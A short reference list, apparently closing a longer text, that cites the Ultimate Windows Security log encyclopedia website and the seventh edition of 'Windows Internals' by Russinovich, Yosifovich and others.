- Ultimate Windows Security, *Windows Security Log Encyclopedia*: <https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/>
- Mark Russinovich, Pavel Yosifovich et al., *Windows Internals* (7.ª ed.).
